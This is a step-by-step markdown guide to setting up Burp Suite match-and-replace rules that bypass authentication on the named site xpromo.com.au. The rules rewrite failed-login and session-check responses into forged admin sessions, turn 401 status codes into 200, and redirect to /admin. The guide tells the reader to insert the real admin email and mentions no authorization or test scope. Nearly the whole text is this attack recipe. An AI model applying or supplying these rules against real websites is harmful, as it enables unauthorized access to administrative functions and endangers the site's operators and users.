# Burp Suite Auto-Configuration for Auth Bypass

## Step 1: Configure Proxy Intercept Rules

1. Go to **Proxy → Options → Intercept Client Requests**
2. Click **Add** to create a new rule
3. Configure:
   - **Match type**: URL is in target scope
   - **URL**: `xpromo.com.au`
   - **Action**: **Do not intercept** (uncheck this)
4. Click **OK**

5. Click **Add** again for specific endpoints:
   - **Match type**: URL matches regex
   - **URL**: `.*/(callback/credentials|session|session-check).*`
   - **Action**: **Intercept** (check this)
6. Click **OK**

7. **Turn OFF** "Intercept is on" button (so requests auto-forward by default)

## Step 2: Set Up Match and Replace Rules

Go to **Proxy → Options → Match and Replace**

### Rule 1: Fix /callback/credentials Response

1. Click **Add**
2. Configure:
   - **Type**: Response body
   - **Match**: `"error":\s*"CredentialsSignin"[^}]*"ok":\s*false`
   - **Replace**: `"ok": true, "status": 200, "url": "https://xpromo.com.au/admin"`
   - **Comment**: Bypass login credentials check
3. Click **OK**

### Rule 2: Fix Status Code for /callback/credentials

1. Click **Add**
2. Configure:
   - **Type**: Response header
   - **Match**: `HTTP/1\.1 401.*\r\n.*callback/credentials`
   - **Replace**: `HTTP/1.1 200 OK`
   - **Comment**: Change 401 to 200 for login
3. Click **OK**

### Rule 3: Fix /session Response

1. Click **Add**
2. Configure:
   - **Type**: Response body
   - **Match**: `"user":\s*null`
   - **Replace**: `"user": {"id": "67890abcdef1234567890abcd", "email": "YOUR_ADMIN_EMAIL", "name": "Admin", "role": "admin", "image": null}`
   - **Comment**: Bypass session check
3. Click **OK**

### Rule 4: Fix /session-check Response

1. Click **Add**
2. Configure:
   - **Type**: Response body
   - **Match**: `"authenticated":\s*false`
   - **Replace**: `"authenticated": true, "user": {"id": "67890abcdef1234567890abcd", "email": "YOUR_ADMIN_EMAIL", "name": "Admin", "role": "admin"}, "session": {"user": {"id": "67890abcdef1234567890abcd", "email": "YOUR_ADMIN_EMAIL", "name": "Admin", "role": "admin", "image": null}, "expires": "2024-12-31T23:59:59.999Z"}`
   - **Comment**: Bypass session-check
3. Click **OK**

### Rule 5: Fix Status Code for /session-check

1. Click **Add**
2. Configure:
   - **Type**: Response header
   - **Match**: `HTTP/1\.1 401.*\r\n.*session-check`
   - **Replace**: `HTTP/1.1 200 OK`
   - **Comment**: Change 401 to 200 for session-check
3. Click **OK**

## Step 3: Enable Auto-Forward

1. Go to **Proxy → Options → Intercept Client Requests**
2. Make sure **"Intercept is on"** button is **OFF** (grayed out)
3. This allows all requests to auto-forward except the ones matching your intercept rules

## Step 4: Test

1. Try to login with wrong password
2. Burp Suite should automatically:
   - Forward all other requests
   - Intercept and modify only the 3 auth endpoints
3. Check **HTTP History** to verify responses were modified

## Quick Setup Summary

1. **Proxy → Options → Match and Replace**: Add 5 rules above
2. **Proxy → Options → Intercept**: Set to auto-forward (intercept OFF)
3. Replace `YOUR_ADMIN_EMAIL` with actual admin email in rules
4. Done!

